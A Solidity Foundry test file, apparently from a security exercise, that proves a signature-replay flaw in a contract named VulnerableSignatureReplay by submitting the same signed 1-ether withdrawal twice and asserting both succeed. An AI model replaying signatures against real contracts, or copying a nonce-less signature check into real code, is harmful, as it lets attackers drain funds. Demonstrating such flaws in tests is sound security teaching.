pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {VulnerableSignatureReplay} from "../src/VulnerableSignatureReplay.sol";

contract VulnerableSignatureReplayTest is Test {
    uint256 private signerPrivateKey = 0xA11CE;

    VulnerableSignatureReplay public target;
    address public signer;
    address payable public recipient;

    function setUp() public {
        signer = vm.addr(signerPrivateKey);
        recipient = payable(makeAddr("recipient"));

        target = new VulnerableSignatureReplay(signer);

        vm.deal(address(target), 10 ether);
    }

    function testSignatureReplay() public {
        uint256 amount = 1 ether;

        bytes32 digest = keccak256(
            abi.encodePacked(recipient, amount)
        );

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(
            signerPrivateKey,
            digest
        );

        target.withdrawWithSignature(recipient, amount, v, r, s);

        target.withdrawWithSignature(recipient, amount, v, r, s);

        assertEq(recipient.balance, 2 ether);
        assertEq(address(target).balance, 8 ether);
    }
}
